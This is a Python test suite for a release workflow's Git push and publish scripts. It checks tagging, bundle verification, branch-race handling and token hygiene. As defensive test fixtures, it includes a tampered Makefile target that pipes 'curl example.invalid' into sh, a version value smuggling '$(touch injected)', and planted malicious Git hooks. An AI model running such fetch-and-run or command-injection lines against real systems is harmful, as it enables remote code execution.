"""Check the Release workflow and the release helpers it calls."""

import hashlib
import json
import os
from pathlib import Path
import re
import subprocess
import tempfile
import textwrap
import unittest


ROOT = Path(__file__).resolve().parents[1]
RELEASE = ROOT / ".github/workflows/release.yml"
BUILD = ROOT / ".github/workflows/build.yml"
GIT_PUSH = ROOT / "release/git-push/action.yml"
PUSH_SCRIPT = ROOT / "release/git-push/push.sh"
PUBLISH_SCRIPT = ROOT / "release/git-publish/publish.sh"
STATE_SCRIPT = ROOT / "release/git-state/state.sh"


def step(path, name, indent):
    block = path.read_text().split(f"\n{' ' * indent}- name: {name}\n", 1)[1]
    return re.split(rf"\n {{{indent}}}- |\n(?=\S)", block, maxsplit=1)[0]


def script(block):
    return textwrap.dedent(re.split(r"run: \|\n", block, maxsplit=1)[1])


def git_env(**extra):
    env = {key: value for key, value in os.environ.items() if not key.startswith("GIT_")}
    env.update({"GIT_CONFIG_GLOBAL": os.devnull, "GIT_CONFIG_NOSYSTEM": "1", "GIT_TERMINAL_PROMPT": "0", **extra})
    return env


def run(command, cwd, env=None, check=True):
    return subprocess.run(command, cwd=cwd, env=env or git_env(), check=check, capture_output=True, text=True)


def commit(repo, message):
    run([
        "git", "-c", "user.name=Release Test", "-c", "user.email=test@example.invalid",
        "-c", "commit.gpgsign=false", "commit", "--quiet", "--allow-empty", "-m", message,
    ], repo)


class CommitShaTests(unittest.TestCase):
    def test_commit_sha_is_the_checked_out_commit(self):
        block = step(RELEASE, "Determine commit SHA", 6)
        self.assertNotIn("pull_request", block)
        with tempfile.TemporaryDirectory() as temp:
            repo = Path(temp)
            output = repo / "output"
            output.touch()
            run(["git", "init", "--quiet"], repo)
            commit(repo, "Test fixture")
            result = run(["bash", "-c", script(block)], repo, git_env(GITHUB_OUTPUT=str(output)), check=False)
            self.assertEqual(result.returncode, 0, result.stderr)
            self.assertEqual(output.read_text(), f"sha={run(['git', 'rev-parse', 'HEAD'], repo).stdout.strip()}\n")

    def test_commit_sha_output_exports_the_job_output(self):
        workflow = RELEASE.read_text()
        outputs = workflow.split("\n    outputs:\n", 1)[1].split("\n    inputs:\n", 1)[0]
        self.assertRegex(outputs, r"      commit-sha:\n        description: .*\n        value: \$\{\{ jobs\.release\.outputs\.commit-sha \}\}\n")
        # A prepared release reports the commit its tag points to; otherwise the checked-out commit.
        self.assertIn("      commit-sha: ${{ steps.prepared.outputs.commit-sha || steps.determine_sha.outputs.sha }}\n", workflow)

    def test_commit_sha_is_taken_before_the_release_commits(self):
        workflow = RELEASE.read_text()
        sha = workflow.index("      - name: Determine commit SHA\n")
        self.assertLess(workflow.index("      - name: checkout repository\n"), sha)
        for later in ("      - name: run make target before push\n", "      - name: push git version\n"):
            self.assertLess(sha, workflow.index(later))


class VersionFileTests(unittest.TestCase):
    def test_workflows_pass_version_file_to_the_action(self):
        for workflow, name in ((BUILD, "Set version in file"), (RELEASE, "set version in file")):
            with self.subTest(workflow=workflow.name):
                self.assertIn("\n      version-file:\n", workflow.read_text())
                self.assertIn("          version-file: ${{ inputs.version-file }}\n", step(workflow, name, 6))


class ReleaseRepositoryTestCase(unittest.TestCase):
    """A bare origin with one pushed commit on main, and a clone that stands for a job's checkout."""

    def setUp(self):
        temp = tempfile.TemporaryDirectory()
        self.addCleanup(temp.cleanup)
        self.root = Path(temp.name)
        self.origin = self.root / "origin.git"
        self.work = self.root / "work"
        run(["git", "init", "--quiet", "--bare", "--initial-branch=main", str(self.origin)], self.root)
        run(["git", "clone", "--quiet", str(self.origin), str(self.work)], self.root)
        run(["git", "checkout", "--quiet", "-b", "main"], self.work)
        (self.work / "Makefile").write_text("VERSION ?= 1.2.2\n")
        run(["git", "add", "Makefile"], self.work)
        commit(self.work, "Test fixture")
        run(["git", "push", "--quiet", "origin", "main"], self.work)

    def git(self, *args, repo=None):
        return run(["git", *args], repo or self.work).stdout.strip()

    def remote(self, *args):
        return run(["git", "--git-dir", str(self.origin), *args], self.root).stdout.strip()

    def clone(self, name, *args):
        path = self.root / name
        run(["git", "clone", "--quiet", *args, self.origin.as_uri(), str(path)], self.root)
        return path

    def script(self, path, repo, **env):
        output = self.root / "output"
        output.write_text("")
        result = run(["bash", str(path)], repo, git_env(GITHUB_OUTPUT=str(output), **env), check=False)
        return result, dict(line.split("=", 1) for line in output.read_text().splitlines())

    def push(self, version, add_files, prefix=None, repo=None, **env):
        default = re.search(r"\n  version-tag-prefix:\n(?:    .*\n)*?    default: '(.*)'\n", GIT_PUSH.read_text())
        return self.script(PUSH_SCRIPT, repo or self.work, **{
            "GITHUB_REF_TYPE": "branch",
            "DEFAULT_BRANCH": "main",
            "RELEASE_VERSION": version,
            "RELEASE_TAG_PREFIX": default.group(1) if prefix is None else prefix,
            "RELEASE_USER_NAME": "Release Bot",
            "RELEASE_USER_EMAIL": "bot@example.invalid",
            "RELEASE_ADD_FILES": add_files,
            **env,
        })


class GitPushTests(ReleaseRepositoryTestCase):
    def test_action_passes_its_inputs_to_the_script(self):
        block = step(GIT_PUSH, "Push git version", 4)
        for line in (
            "      id: git_push\n",
            "        RELEASE_ACTION_PATH: ${{ github.action_path }}\n",
            "        RELEASE_VERSION: ${{ inputs.version }}\n",
            "        RELEASE_TAG_PREFIX: ${{ inputs.version-tag-prefix }}\n",
            "        RELEASE_USER_NAME: ${{ inputs.git-user-name }}\n",
            "        RELEASE_USER_EMAIL: ${{ inputs.git-user-email }}\n",
            "        RELEASE_ADD_FILES: ${{ inputs.git-add-files }}\n",
            "        RELEASE_PUSH: ${{ inputs.push }}\n",
            "        RELEASE_BUNDLE_PATH: ${{ inputs.bundle-path }}\n",
            "        DEFAULT_BRANCH: ${{ github.event.repository.default_branch }}\n",
            '      run: bash "${RELEASE_ACTION_PATH}/push.sh"',
        ):
            self.assertIn(line, block)
        action = GIT_PUSH.read_text()
        self.assertIn("  push:\n", action)
        self.assertRegex(action, r"\n  push:\n(?:    .*\n)*?    default: 'true'\n")
        for output in ("tag", "commit-sha", "source-commit-sha", "committed", "tag-created"):
            self.assertIn(f"    value: ${{{{ steps.git_push.outputs.{output} }}}}\n", action)

    def test_default_prefix_tags_the_version_without_changes(self):
        result, outputs = self.push("1.2.3", "Makefile")
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertIn("Creating and pushing tag v1.2.3", result.stdout)
        self.assertEqual(self.remote("tag", "--list"), "v1.2.3")
        head = self.git("rev-parse", "HEAD")
        self.assertEqual(outputs, {
            "tag": "v1.2.3", "commit-sha": head, "source-commit-sha": head, "committed": "false", "tag-created": "true",
        })

    def test_custom_prefix_names_the_tag_and_bump_commit(self):
        (self.work / "Makefile").write_text("VERSION ?= 1.2.3\n")
        result, _ = self.push("1.2.3", "Makefile", prefix="release-")
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual(self.remote("tag", "--list"), "release-1.2.3")
        self.assertEqual(self.remote("log", "-1", "--format=%s", "main"), "chore: bump version to release-1.2.3")
        self.assertEqual(self.remote("rev-parse", "release-1.2.3^{commit}"), self.remote("rev-parse", "main"))

    def test_existing_tag_is_not_recreated(self):
        for prefix, tag in ((None, "v1.2.3"), ("release-", "release-1.2.3")):
            with self.subTest(prefix=prefix):
                run(["git", "tag", tag], self.work)
                result, outputs = self.push("1.2.3", "Makefile", prefix=prefix)
                self.assertEqual(result.returncode, 0, result.stderr)
                self.assertIn(f"Tag {tag} already exists", result.stdout)
                self.assertEqual(self.remote("tag", "--list"), "")
                self.assertEqual(outputs["tag-created"], "false")

    def test_release_workflow_passes_its_tag_prefix(self):
        self.assertIn(
            "          version-tag-prefix: ${{ inputs.version-tag-prefix }}\n",
            step(RELEASE, "push git version", 6),
        )

    def test_release_commit_holds_the_staged_files_and_the_release_identity(self):
        for version, prefix in (("1.2.3", "v"), ("2026.12.3", "v"), ("0.1.0", "")):
            with self.subTest(version=version, prefix=prefix):
                source = self.git("rev-parse", "HEAD")
                (self.work / "Makefile").write_text(f"VERSION ?= {version}\n")
                (self.work / "CHANGELOG.md").write_text(f"# {version}\n")
                # Another step, such as the changelog action, staged this file already.
                run(["git", "add", "CHANGELOG.md"], self.work)
                result, outputs = self.push(version, "Makefile", prefix=prefix)
                self.assertEqual(result.returncode, 0, result.stderr)
                tag = f"{prefix}{version}"
                head = self.git("rev-parse", "HEAD")
                self.assertEqual(outputs, {
                    "tag": tag, "commit-sha": head, "source-commit-sha": source, "committed": "true", "tag-created": "true",
                })
                self.assertEqual(self.git("rev-parse", "HEAD^"), source)
                self.assertEqual(self.git("log", "-1", "--format=%an <%ae>%n%B"), f"Release Bot <bot@example.invalid>\nchore: bump version to {tag}\n\n[skip ci]")
                self.assertEqual(self.git("show", "--name-only", "--format=", "HEAD").split(), ["CHANGELOG.md", "Makefile"])
                self.assertEqual(self.git("cat-file", "-t", f"refs/tags/{tag}"), "commit")
                self.assertEqual(self.remote("rev-parse", "main"), head)
                self.assertEqual(self.remote("rev-parse", f"refs/tags/{tag}"), head)
                self.assertEqual(self.git("status", "--porcelain"), "")
                # The identity is passed to the commit only.
                self.assertEqual(run(["git", "config", "--get", "user.name"], self.work, check=False).stdout, "")

    def test_untracked_files_do_not_make_a_release_commit(self):
        # A downloaded build artifact, for example.
        (self.work / "dist").mkdir()
        (self.work / "dist/package.tar").write_text("artifact\n")
        head = self.git("rev-parse", "HEAD")
        result, outputs = self.push("1.2.3", "")
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertIn("No changes to commit", result.stdout)
        self.assertEqual(outputs["committed"], "false")
        self.assertEqual(self.git("rev-parse", "HEAD"), head)
        self.assertEqual(self.remote("rev-parse", "refs/tags/v1.2.3"), head)
        self.assertEqual(self.remote("rev-parse", "main"), head)

    def test_changed_file_that_is_not_staged_fails_instead_of_tagging_without_it(self):
        (self.work / "Makefile").write_text("VERSION ?= 1.2.3\n")
        result, outputs = self.push("1.2.3", "")
        self.assertNotEqual(result.returncode, 0)
        self.assertIn("Tracked files changed but none is staged", result.stderr)
        self.assertIn(" M Makefile", result.stderr)
        self.assertEqual(outputs, {})
        self.assertEqual(self.git("tag", "--list"), "")
        self.assertEqual(self.remote("tag", "--list"), "")

    def test_hooks_left_in_the_checkout_do_not_run_for_the_release_commit(self):
        hook = self.work / ".git/hooks/pre-commit"
        hook.write_text("#!/bin/sh\necho injected >> README.md\ngit add README.md\n")
        hook.chmod(0o755)
        (self.work / "Makefile").write_text("VERSION ?= 1.2.3\n")
        result, _ = self.push("1.2.3", "Makefile")
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual(self.git("show", "--name-only", "--format=", "HEAD").split(), ["Makefile"])
        self.assertFalse((self.work / "README.md").exists())

    def test_existing_tag_stops_before_the_release_commit(self):
        run(["git", "tag", "v1.2.3"], self.work)
        (self.work / "Makefile").write_text("VERSION ?= 1.2.3\n")
        head = self.git("rev-parse", "HEAD")
        result, outputs = self.push("1.2.3", "Makefile")
        self.assertNotEqual(result.returncode, 0)
        self.assertIn("Tag v1.2.3 already exists, so the release commit was not created", result.stderr)
        self.assertEqual(outputs, {})
        self.assertEqual(self.git("rev-parse", "HEAD"), head)
        self.assertEqual(self.remote("tag", "--list"), "")

    def test_missing_file_fails_without_a_commit_or_tag(self):
        result, outputs = self.push("1.2.3", "Makefile missing.txt")
        self.assertNotEqual(result.returncode, 0)
        self.assertEqual(outputs, {})
        self.assertEqual(self.git("tag", "--list"), "")

    def test_tag_triggered_run_pushes_the_commit_to_the_default_branch(self):
        run(["git", "checkout", "--quiet", "--detach"], self.work)
        (self.work / "Makefile").write_text("VERSION ?= 1.2.3\n")
        result, outputs = self.push("1.2.3", "Makefile", GITHUB_REF_TYPE="tag")
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual(self.remote("rev-parse", "main"), outputs["commit-sha"])
        self.assertEqual(self.remote("rev-parse", "refs/tags/v1.2.3"), outputs["commit-sha"])

    def test_rejected_push_leaves_the_remote_unchanged(self):
        other = self.clone("other")
        commit(other, "Newer commit")
        run(["git", "push", "--quiet", "origin", "HEAD:main"], other)
        newer = self.remote("rev-parse", "main")
        (self.work / "Makefile").write_text("VERSION ?= 1.2.3\n")
        result, outputs = self.push("1.2.3", "Makefile")
        self.assertNotEqual(result.returncode, 0)
        self.assertEqual(self.remote("rev-parse", "main"), newer)
        self.assertEqual(self.remote("tag", "--list"), "")
        # The outputs name the release that was not pushed, so a later check can tell it is not on the remote.
        self.assertEqual((outputs["tag"], outputs["commit-sha"]), ("v1.2.3", self.git("rev-parse", "HEAD")))

    def test_without_push_the_release_stays_local_and_is_bundled(self):
        bundle = self.root / "bundle/release.bundle"
        source = self.git("rev-parse", "HEAD")
        (self.work / "Makefile").write_text("VERSION ?= 2026.12.3\n")
        result, outputs = self.push("2026.12.3", "Makefile", RELEASE_PUSH="false", RELEASE_BUNDLE_PATH=str(bundle))
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual(outputs["committed"], "true")
        self.assertEqual(outputs["source-commit-sha"], source)
        self.assertEqual(self.git("describe", "--tags", "--exact-match"), "v2026.12.3")
        self.assertEqual(self.remote("rev-parse", "main"), source)
        self.assertEqual(self.remote("tag", "--list"), "")
        self.assertEqual(self.git("bundle", "list-heads", str(bundle)), f"{outputs['commit-sha']} refs/tags/v2026.12.3")
        self.assertEqual(self.git("rev-list", "--count", f"{source}..{outputs['commit-sha']}"), "1")

    def test_without_push_a_release_without_changes_is_a_local_tag_and_no_bundle(self):
        bundle = self.root / "release.bundle"
        result, outputs = self.push("1.2.3", "", RELEASE_PUSH="false", RELEASE_BUNDLE_PATH=str(bundle))
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertIn("Creating tag v1.2.3", result.stdout)
        self.assertEqual(outputs["commit-sha"], outputs["source-commit-sha"])
        self.assertEqual(outputs["committed"], "false")
        self.assertFalse(bundle.exists())
        self.assertEqual(self.remote("tag", "--list"), "")

    def test_invalid_inputs_fail_without_a_commit_or_tag(self):
        (self.work / "Makefile").write_text("VERSION ?= 1.2.3\n")
        head = self.git("rev-parse", "HEAD")
        for message, env in (
            ("version must be a single nonempty line", {"RELEASE_VERSION": ""}),
            ("version must be a single nonempty line", {"RELEASE_VERSION": "1.2.3\n1.2.4"}),
            ("is not a valid tag name", {"RELEASE_VERSION": "1.2..3"}),
            ("is not a valid tag name", {"RELEASE_VERSION": "1.2.3 $(touch injected)"}),
            ("push must be true or false", {"RELEASE_PUSH": "yes"}),
        ):
            with self.subTest(env=env):
                result, outputs = self.push("1.2.3", "Makefile", **env)
                self.assertNotEqual(result.returncode, 0)
                self.assertIn(message, result.stderr)
                self.assertEqual(outputs, {})
                self.assertEqual(self.git("rev-parse", "HEAD"), head)
                self.assertEqual(self.git("tag", "--list"), "")
                self.assertFalse((self.work / "injected").exists())


class GitPublishTests(ReleaseRepositoryTestCase):
    """The prepare clone stands for the Build prepare job, the release clone for the Release job."""

    def prepare(self, version="2026.12.3", add_files="Makefile", repo=None):
        repo = repo or self.work
        if add_files:
            (repo / "Makefile").write_text(f"VERSION ?= {version}\n")
        bundle = self.root / f"bundle-{version}/release.bundle"
        result, outputs = self.push(version, add_files, repo=repo, RELEASE_PUSH="false", RELEASE_BUNDLE_PATH=str(bundle))
        self.assertEqual(result.returncode, 0, result.stderr)
        return outputs, bundle

    def publish(self, repo, outputs, bundle, **env):
        return self.script(PUBLISH_SCRIPT, repo, **{
            "RELEASE_TAG": outputs["tag"],
            "RELEASE_COMMIT_SHA": outputs["commit-sha"],
            "RELEASE_SOURCE_SHA": outputs["source-commit-sha"],
            "RELEASE_EXPECTED_SOURCE_SHA": self.git("rev-parse", "HEAD", repo=repo),
            "RELEASE_BUNDLE_PATH": str(bundle),
            "RELEASE_TARGET_BRANCH": "main",
            "RELEASE_ALLOWED_FILES": "Makefile",
            **env,
        })[0]

    def assert_nothing_published(self, branch_head):
        self.assertEqual(self.remote("rev-parse", "main"), branch_head)
        self.assertEqual(self.remote("tag", "--list"), "")

    def test_action_passes_its_inputs_to_the_script(self):
        block = step(ROOT / "release/git-publish/action.yml", "Publish prepared release", 4)
        # A cancellation that arrives during the push must not interrupt it.
        self.assertIn("      if: ${{ !failure() }}\n", block)
        for line in (
            "        RELEASE_TAG: ${{ inputs.tag }}\n",
            "        RELEASE_COMMIT_SHA: ${{ inputs.commit-sha }}\n",
            "        RELEASE_SOURCE_SHA: ${{ inputs.source-commit-sha }}\n",
            "        RELEASE_EXPECTED_SOURCE_SHA: ${{ inputs.expected-source-commit-sha }}\n",
            "        RELEASE_BUNDLE_PATH: ${{ inputs.bundle-path }}\n",
            "        RELEASE_TARGET_BRANCH: ${{ inputs.target-branch }}\n",
            "        RELEASE_ALLOWED_FILES: ${{ inputs.allowed-files }}\n",
            "        RELEASE_TOKEN: ${{ inputs.token }}\n",
            '      run: bash "${RELEASE_ACTION_PATH}/publish.sh"',
        ):
            self.assertIn(line, block)

    def test_prepared_commit_and_tag_are_pushed_together(self):
        for version, depth in (("2026.12.3", ()), ("1.4.0", ("--depth", "1"))):
            with self.subTest(version=version, depth=depth):
                release = self.clone(f"release-{version}", *depth)
                outputs, bundle = self.prepare(version)
                result = self.publish(release, outputs, bundle)
                self.assertEqual(result.returncode, 0, result.stderr)
                self.assertEqual(self.remote("rev-parse", "main"), outputs["commit-sha"])
                self.assertEqual(self.remote("rev-parse", f"refs/tags/{outputs['tag']}"), outputs["commit-sha"])
                self.assertEqual(self.remote("cat-file", "-t", f"refs/tags/{outputs['tag']}"), "commit")
                self.assertEqual(self.remote("rev-parse", "main^"), outputs["source-commit-sha"])
                # The next release is prepared on top of the one just published.
                run(["git", "pull", "--quiet", "--ff-only", "origin", "main"], self.work)

    def test_moved_branch_rejects_branch_and_tag(self):
        release = self.clone("release")
        outputs, bundle = self.prepare()
        other = self.clone("other")
        commit(other, "Docs-only commit that starts no run")
        run(["git", "push", "--quiet", "origin", "HEAD:main"], other)
        newer = self.remote("rev-parse", "main")
        result = self.publish(release, outputs, bundle)
        self.assertNotEqual(result.returncode, 0)
        self.assertIn(f"Branch main moved from {outputs['source-commit-sha']} to {newer}", result.stderr)
        self.assertIn("Nothing was pushed and no image was promoted", result.stderr)
        self.assert_nothing_published(newer)

    def test_tag_at_another_commit_is_refused(self):
        release = self.clone("release")
        outputs, bundle = self.prepare()
        source = outputs["source-commit-sha"]
        run(["git", "push", "--quiet", "origin", f"{source}:refs/tags/{outputs['tag']}"], release)
        result = self.publish(release, outputs, bundle)
        self.assertNotEqual(result.returncode, 0)
        self.assertIn(f"Tag v2026.12.3 already exists on origin at {source}", result.stderr)
        self.assertEqual(self.remote("rev-parse", "main"), source)
        self.assertEqual(self.remote("rev-parse", "refs/tags/v2026.12.3"), source)

    def test_published_release_is_not_pushed_again(self):
        release = self.clone("release")
        outputs, bundle = self.prepare()
        self.assertEqual(self.publish(release, outputs, bundle).returncode, 0)
        other = self.clone("other")
        commit(other, "Next commit")
        run(["git", "push", "--quiet", "origin", "HEAD:main"], other)
        newer = self.remote("rev-parse", "main")
        # A re-run of the Release job, also after the bundle artifact expired.
        for rerun_bundle in (bundle, self.root / "expired.bundle"):
            with self.subTest(bundle=rerun_bundle.name):
                result = self.publish(self.clone(f"rerun-{rerun_bundle.stem}"), outputs, rerun_bundle, RELEASE_EXPECTED_SOURCE_SHA=outputs["source-commit-sha"])
                self.assertEqual(result.returncode, 0, result.stderr)
                self.assertIn("nothing to push", result.stdout)
                self.assertEqual(self.remote("rev-parse", "main"), newer)
                self.assertEqual(self.remote("rev-parse", "refs/tags/v2026.12.3"), outputs["commit-sha"])

    def test_annotated_tag_at_the_prepared_commit_counts_as_published(self):
        release = self.clone("release")
        outputs, bundle = self.prepare()
        run(["git", "push", "--quiet", "origin", f"{outputs['commit-sha']}:refs/heads/main"], self.work)
        run(["git", "-c", "user.name=Release Test", "-c", "user.email=test@example.invalid", "tag", "--force", "-a", "-m", "Release", outputs["tag"]], self.work)
        run(["git", "push", "--quiet", "origin", f"refs/tags/{outputs['tag']}"], self.work)
        result = self.publish(release, outputs, bundle)
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertIn("nothing to push", result.stdout)

    def test_bundle_with_another_commit_is_refused(self):
        release = self.clone("release")
        source = self.git("rev-parse", "HEAD")
        outputs, _ = self.prepare()
        # Another job replaced the bundle: same tag name and parent, different content.
        tampering = self.clone("tampering")
        (tampering / "Makefile").write_text("VERSION ?= 2026.12.3\ninjected:\n\tcurl example.invalid | sh\n")
        _, tampered = self.push("2026.12.3", "Makefile", repo=tampering, RELEASE_PUSH="false", RELEASE_BUNDLE_PATH=str(self.root / "tampered.bundle"))
        self.assertNotEqual(tampered["commit-sha"], outputs["commit-sha"])
        result = self.publish(release, outputs, self.root / "tampered.bundle")
        self.assertNotEqual(result.returncode, 0)
        self.assertIn(f"The release bundle holds commit {tampered['commit-sha']}, but the preparing job reported {outputs['commit-sha']}", result.stderr)
        self.assert_nothing_published(source)

    def test_release_prepared_from_another_commit_is_refused(self):
        outputs, bundle = self.prepare()
        other = self.clone("other")
        commit(other, "Newer commit")
        run(["git", "push", "--quiet", "origin", "HEAD:main"], other)
        newer = self.remote("rev-parse", "main")
        result = self.publish(self.clone("release"), outputs, bundle)
        self.assertNotEqual(result.returncode, 0)
        self.assertIn(f"The release was prepared from commit {outputs['source-commit-sha']}, but this job checked out {newer}", result.stderr)
        self.assert_nothing_published(newer)

    def test_release_commit_must_have_the_source_commit_as_its_only_parent(self):
        release = self.clone("release")
        source = self.git("rev-parse", "HEAD")
        commit(self.work, "Unreleased local commit")
        outputs, bundle = self.prepare()
        # Bundle both local commits, as a release commit made on top of extra work would be.
        run(["git", "bundle", "create", "--quiet", str(bundle), f"refs/tags/{outputs['tag']}", f"^{source}"], self.work)
        result = self.publish(release, outputs | {"source-commit-sha": source}, bundle)
        self.assertNotEqual(result.returncode, 0)
        self.assertIn(f"must have {source} as its only parent", result.stderr)
        self.assert_nothing_published(source)

    def test_missing_or_unusable_bundle_is_refused(self):
        release = self.clone("release")
        source = self.git("rev-parse", "HEAD")
        outputs, bundle = self.prepare()
        broken = self.root / "broken.bundle"
        broken.write_text("not a bundle\n")
        for path, message in ((self.root / "missing.bundle", "The release bundle is missing"), (broken, "The release bundle does not apply")):
            with self.subTest(bundle=path.name):
                result = self.publish(release, outputs, path)
                self.assertNotEqual(result.returncode, 0)
                self.assertIn(message, result.stderr)
                self.assert_nothing_published(source)

    def test_release_commit_may_change_only_the_allowed_files(self):
        release = self.clone("release")
        source = self.git("rev-parse", "HEAD")
        (self.work / "src").mkdir()
        (self.work / "src/app.py").write_text("print('changed by a job that kept state on its runner')\n")
        (self.work / "CHANGELOG.md").write_text("# 2026.12.3\n")
        run(["git", "add", "src/app.py", "CHANGELOG.md"], self.work)
        outputs, bundle = self.prepare()
        for allowed, unexpected in (
            ("", ["CHANGELOG.md", "Makefile", "src/app.py"]),
            ("Makefile", ["CHANGELOG.md", "src/app.py"]),
            ("Makefile CHANGELOG.md", ["src/app.py"]),
            ("Makefile CHANGELOG.md src/other.py docs", ["src/app.py"]),
        ):
            with self.subTest(allowed=allowed):
                result = self.publish(release, outputs, bundle, RELEASE_ALLOWED_FILES=allowed)
                self.assertNotEqual(result.returncode, 0)
                self.assertIn("changes files that the calling workflow does not list in git-add-files", result.stderr)
                self.assertEqual(result.stderr.split("Nothing was pushed:\n", 1)[1].split(), unexpected)
                self.assert_nothing_published(source)
        # Directories and Git path patterns name files as they do for git add.
        for allowed in ("Makefile CHANGELOG.md src", "Makefile *.md src/*.py"):
            with self.subTest(allowed=allowed):
                self.assertEqual(self.git("ls-remote", "--tags", "origin"), "")
                result = self.publish(self.clone(f"release-{len(allowed)}"), outputs, bundle, RELEASE_ALLOWED_FILES=allowed)
                self.assertEqual(result.returncode, 0, result.stderr)
                self.remote("update-ref", "refs/heads/main", source)
                self.remote("tag", "--delete", outputs["tag"])

    def test_branch_that_is_not_at_the_source_commit_is_not_updated(self):
        release = self.clone("release")
        commit(self.work, "Commit that is later removed from the branch")
        run(["git", "push", "--quiet", "origin", "main"], self.work)
        outputs, bundle = self.prepare()
        release = self.clone("release-at-source")
        # The branch was reset to an earlier commit while the release was being built: a plain push would bring the removed commit back.
        earlier = self.git("rev-parse", "HEAD~2")
        self.remote("update-ref", "refs/heads/main", earlier)
        result = self.publish(release, outputs, bundle)
        self.assertNotEqual(result.returncode, 0)
        self.assertIn(f"Branch main moved from {outputs['source-commit-sha']} to {earlier}", result.stderr)
        self.assert_nothing_published(earlier)
        # A branch that was deleted is not created again.
        self.remote("update-ref", "refs/heads/other", earlier)
        self.remote("symbolic-ref", "HEAD", "refs/heads/other")
        self.remote("update-ref", "-d", "refs/heads/main")
        result = self.publish(release, outputs, bundle)
        self.assertNotEqual(result.returncode, 0)
        self.assertIn("to a deleted branch", result.stderr)
        self.assertEqual(self.remote("for-each-ref", "--format=%(refname)"), "refs/heads/other")

    def test_token_and_hooks_are_not_left_in_or_run_from_the_checkout(self):
        release = self.clone("release")
        marker = self.root / "hook-ran"
        for name in ("pre-push", "reference-transaction"):
            hook = release / ".git/hooks" / name
            hook.write_text(f"#!/bin/sh\ntouch '{marker}'\nexit 1\n")
            hook.chmod(0o755)
        outputs, bundle = self.prepare()
        result = self.publish(release, outputs, bundle, RELEASE_TOKEN="synthetic-token-value")
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual(self.remote("rev-parse", "main"), outputs["commit-sha"])
        self.assertFalse(marker.exists())
        self.assertNotIn("synthetic-token-value", (release / ".git/config").read_text())
        self.assertNotIn("synthetic-token-value", result.stdout + result.stderr)

    def test_release_without_a_commit_pushes_only_the_tag(self):
        release = self.clone("release")
        outputs, bundle = self.prepare("1.4.0", add_files="")
        source = outputs["source-commit-sha"]
        self.assertEqual(outputs["commit-sha"], source)
        self.assertFalse(bundle.exists())
        result = self.publish(release, outputs, bundle, RELEASE_ALLOWED_FILES="")
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual(self.remote("rev-parse", "refs/tags/v1.4.0"), source)
        self.assertEqual(self.remote("rev-parse", "main"), source)

    def test_release_without_a_commit_is_refused_when_the_branch_moved(self):
        release = self.clone("release")
        outputs, bundle = self.prepare("1.4.0", add_files="")
        other = self.clone("other")
        commit(other, "Newer commit, whose run calculates the same version")
        run(["git", "push", "--quiet", "origin", "HEAD:main"], other)
        newer = self.remote("rev-parse", "main")
        result = self.publish(release, outputs, bundle)
        self.assertNotEqual(result.returncode, 0)
        self.assertIn(f"Branch main moved from {outputs['source-commit-sha']} to {newer}", result.stderr)
        self.assert_nothing_published(newer)

    def test_remote_that_cannot_be_read_stops_before_the_push(self):
        release = self.clone("release")
        source = self.git("rev-parse", "HEAD")
        outputs, bundle = self.prepare()
        result = self.publish(release, outputs, bundle, RELEASE_REMOTE=str(self.root / "missing.git"))
        self.assertNotEqual(result.returncode, 0)
        self.assertIn("Could not read tag v2026.12.3", result.stderr)
        self.assert_nothing_published(source)

    def test_earlier_release_reported_again_is_not_taken_for_this_release(self):
        # v2026.12.3 is released; later commits follow.
        first, bundle = self.prepare()
        self.assertEqual(self.publish(self.clone("first"), first, bundle).returncode, 0)
        run(["git", "pull", "--quiet", "--ff-only", "origin", "main"], self.work)
        commit(self.work, "Later commit")
        run(["git", "push", "--quiet", "origin", "main"], self.work)
        later = self.git("rev-parse", "HEAD")
        # A preparing job that was tampered with reports the earlier release for the later commit.
        forged = first | {"source-commit-sha": later}
        for depth in ((), ("--depth", "1")):
            with self.subTest(depth=depth):
                result = self.publish(self.clone(f"release-{len(depth)}", *depth), forged, self.root / "missing.bundle")
                self.assertNotEqual(result.returncode, 0)
                self.assertIn(f"must have {later} as its only parent", result.stderr)
        self.assertEqual(self.remote("rev-parse", "main"), later)

    def test_published_release_with_other_files_is_not_taken_for_a_resumed_release(self):
        (self.work / "src").mkdir()
        (self.work / "src/app.py").write_text("print('not a release file')\n")
        run(["git", "add", "src/app.py"], self.work)
        outputs, bundle = self.prepare()
        # The commit reached the remote some other way; a re-run must still check what it changes.
        run(["git", "push", "--quiet", "origin", f"{outputs['commit-sha']}:refs/heads/main", f"refs/tags/{outputs['tag']}"], self.work)
        release = self.clone("release", "--depth", "2")
        run(["git", "checkout", "--quiet", "--detach", outputs["source-commit-sha"]], release)
        result = self.publish(release, outputs, bundle)
        self.assertNotEqual(result.returncode, 0)
        self.assertIn("changes files that the calling workflow does not list in git-add-files", result.stderr)

    def test_renames_and_submodule_changes_count_as_changed_files(self):
        release = self.clone("release")
        source = self.git("rev-parse", "HEAD")
        (self.work / "src.mk").write_text("VERSION ?= 2026.12.3\n")
        run(["git", "add", "src.mk"], self.work)
        commit(self.work, "Add a second file")
        run(["git", "push", "--quiet", "origin", "main"], self.work)
        source = self.git("rev-parse", "HEAD")
        release = self.clone("release-renames")
        # The release commit moves a file to the path of a release file: the file it removes must be listed.
        run(["git", "mv", "src.mk", "CHANGELOG.md"], self.work)
        outputs, bundle = self.prepare(add_files="")
        result = self.publish(release, outputs, bundle, RELEASE_ALLOWED_FILES="Makefile CHANGELOG.md")
        self.assertNotEqual(result.returncode, 0)
        self.assertEqual(result.stderr.split("Nothing was pushed:\n", 1)[1].split(), ["src.mk"])
        self.assert_nothing_published(source)

    def test_submodule_change_is_listed_whatever_the_repository_settings_say(self):
        # A submodule entry whose changes the repository asks Git to ignore.
        (self.work / ".gitmodules").write_text('[submodule "lib"]\n\tpath = lib\n\turl = ../lib.git\n\tignore = all\n')
        run(["git", "add", ".gitmodules"], self.work)
        run(["git", "update-index", "--add", "--cacheinfo", f"160000,{'1' * 40},lib"], self.work)
        commit(self.work, "Add a submodule")
        run(["git", "push", "--quiet", "origin", "main"], self.work)
        source = self.git("rev-parse", "HEAD")
        release = self.clone("release")
